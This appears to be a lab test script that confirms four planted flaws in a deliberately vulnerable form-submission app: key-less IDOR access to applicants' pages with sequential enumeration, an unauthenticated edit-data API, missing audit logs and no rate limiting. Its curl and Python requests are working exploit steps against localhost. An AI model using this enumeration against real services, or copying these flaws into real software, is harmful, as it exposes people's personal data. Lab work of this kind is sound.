#!/usr/bin/env bash
# main（脆弱な構成）で4つの層の不備が実際に起きることを確かめる。
# 1項目でも期待どおりに再現しなければ、非ゼロで止まる（修正済みの構成に当てると失敗する）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18860}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# GET して「ステータス 本文ファイル」を得る
fetch() {
  local name="$1" path="$2"
  curl -sS -m 5 -o "$TMP_DIR/${name}.body" -w '%{http_code}' "${BASE_URL}${path}" || echo "000"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-form-desk-lab" and d.get("submissions_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-form-desk-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

db_cid="$(docker compose ps -q db)"
api_cid="$(docker compose ps -q api)"
if [[ -z "$db_cid" || -z "$api_cid" ]]; then
  echo "ERROR: db/api containers of this compose project are not running" >&2
  exit 1
fi
pre_audit="$(docker compose exec -T db psql -U postgres -d lab_form_desk -t -A -c 'SELECT count(*) FROM access_audit_logs;')"
pre_alert="$(docker compose exec -T db psql -U postgres -d lab_form_desk -t -A -c 'SELECT count(*) FROM security_alerts;')"
if ! [[ "$pre_audit" =~ ^[0-9]+$ && "$pre_alert" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read audit/alert counts (pre_audit=${pre_audit} pre_alert=${pre_alert})" >&2
  exit 1
fi

echo "=== [1] Layer 1: result page shows another applicant's entry when the receipt key is simply omitted ==="
st_nokey="$(fetch r1002_nokey /result/1002)"
st_other="$(fetch r1002_otherkey '/result/1002?key=labkey-1003-charlie')"
enum_st=""
for sid in 1001 1002 1003 1004 1005 1006; do
  enum_st+="$(fetch "enum_${sid}" "/result/${sid}") "
done
python3 - "$TMP_DIR" "$st_nokey" "$st_other" "$enum_st" <<'PY'
import pathlib, sys
tmp, st_nokey, st_other, enum_st = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4].split()
body = pathlib.Path(tmp, "r1002_nokey.body").read_text(encoding="utf-8")
if st_nokey != "200":
    sys.exit(f"FAIL: /result/1002 without key returned {st_nokey} (expected 200 on vulnerable main)")
for marker in ("佐藤 花子", "090-0000-0012", "hanako.sato@example.invalid", "東京都サンプル区2-2-2", "結婚記念日"):
    if marker not in body:
        sys.exit(f"FAIL: /result/1002 without key did not expose '{marker}'")
if st_other != "403":
    sys.exit(f"FAIL: /result/1002 with another submission's key returned {st_other} (expected 403: the key check exists only when a key is sent)")
names = ["山田 太郎", "佐藤 花子", "鈴木 一郎", "高橋 次郎", "田中 美咲", "伊藤 健太"]
for sid, st, name in zip(range(1001, 1007), enum_st, names):
    b = pathlib.Path(tmp, f"enum_{sid}.body").read_text(encoding="utf-8")
    if st != "200" or name not in b:
        sys.exit(f"FAIL: sequential /result/{sid} without key did not expose the entry (status={st})")
print("REPRODUCED [1]: wrong key -> 403, but omitting the key shows any applicant's entry; 1001-1006 enumerated by sequential number.")
PY

echo "=== [2] Layer 2: related edit-data API has no key check at all ==="
st_e_other="$(fetch e1002_otherkey '/api/submissions/1002/edit-data?key=labkey-1003-charlie')"
st_e_nokey="$(fetch e1005_nokey /api/submissions/1005/edit-data)"
python3 - "$TMP_DIR" "$st_e_other" "$st_e_nokey" <<'PY'
import json, pathlib, sys
tmp, st_other, st_nokey = sys.argv[1:4]
if st_other != "200" or st_nokey != "200":
    sys.exit(f"FAIL: edit-data expected 200/200 on vulnerable main, got {st_other}/{st_nokey}")
a = json.loads(pathlib.Path(tmp, "e1002_otherkey.body").read_text(encoding="utf-8"))
b = json.loads(pathlib.Path(tmp, "e1005_nokey.body").read_text(encoding="utf-8"))
if not (a.get("applicant_name") == "佐藤 花子" and a.get("phone") == "090-0000-0012" and a.get("answers", {}).get("記念日") == "結婚記念日"):
    sys.exit(f"FAIL: edit-data 1002 with another key did not expose the entry: {a}")
if not (b.get("applicant_name") == "田中 美咲" and b.get("email") == "misaki.tanaka@example.invalid"):
    sys.exit(f"FAIL: edit-data 1005 without key did not expose the entry: {b}")
print("REPRODUCED [2]: edit-data returned 1002 with 1003's key and 1005 with no key (same cause left in a related function).")
PY

echo "=== [3] Layer 3: none of the above accesses (allowed or denied) is recorded ==="
post_audit="$(docker compose exec -T db psql -U postgres -d lab_form_desk -t -A -c 'SELECT count(*) FROM access_audit_logs;')"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: access_audit_logs grew from ${pre_audit} to ${post_audit} (expected no records on vulnerable main)" >&2
  exit 1
fi
echo "REPRODUCED [3]: access_audit_logs stayed at ${post_audit} rows after 10 result/edit-data accesses including a 403."

echo "=== [4] Layer 4: 40 rapid failed/unauthorized accesses from one client are never blocked ==="
docker compose exec -T api python3 - <<'PY'
import json, sys, urllib.error, urllib.request

def get(path):
    try:
        with urllib.request.urlopen(f"http://gateway:8080{path}", timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

statuses = []
for i in range(40):
    if i % 2 == 0:
        st, _ = get(f"/result/1003?key=burst-wrong-{i}")
    else:
        st, _ = get(f"/api/submissions/1003/edit-data?key=burst-wrong-{i}")
    statuses.append(st)
if 429 in statuses or 503 in statuses:
    sys.exit(f"FAIL: client was rate limited on vulnerable main: {statuses}")
st, body = get("/api/submissions/1003/edit-data?key=burst-wrong-final")
if st != 200 or json.loads(body).get("applicant_name") != "鈴木 一郎":
    sys.exit(f"FAIL: after the burst the client could not read 1003 (status={st})")
print(f"REPRODUCED [4]: 40 rapid wrong-key requests -> statuses {sorted(set(statuses))}, never 429; 1003 still readable afterwards.")
PY
post_alert="$(docker compose exec -T db psql -U postgres -d lab_form_desk -t -A -c 'SELECT count(*) FROM security_alerts;')"
if [[ "$post_alert" != "$pre_alert" ]]; then
  echo "FAIL: security_alerts grew from ${pre_alert} to ${post_alert} (expected no alert on vulnerable main)" >&2
  exit 1
fi
echo "REPRODUCED [4]: security_alerts stayed at ${post_alert} rows."

echo "ALL 4 ISSUES REPRODUCED"
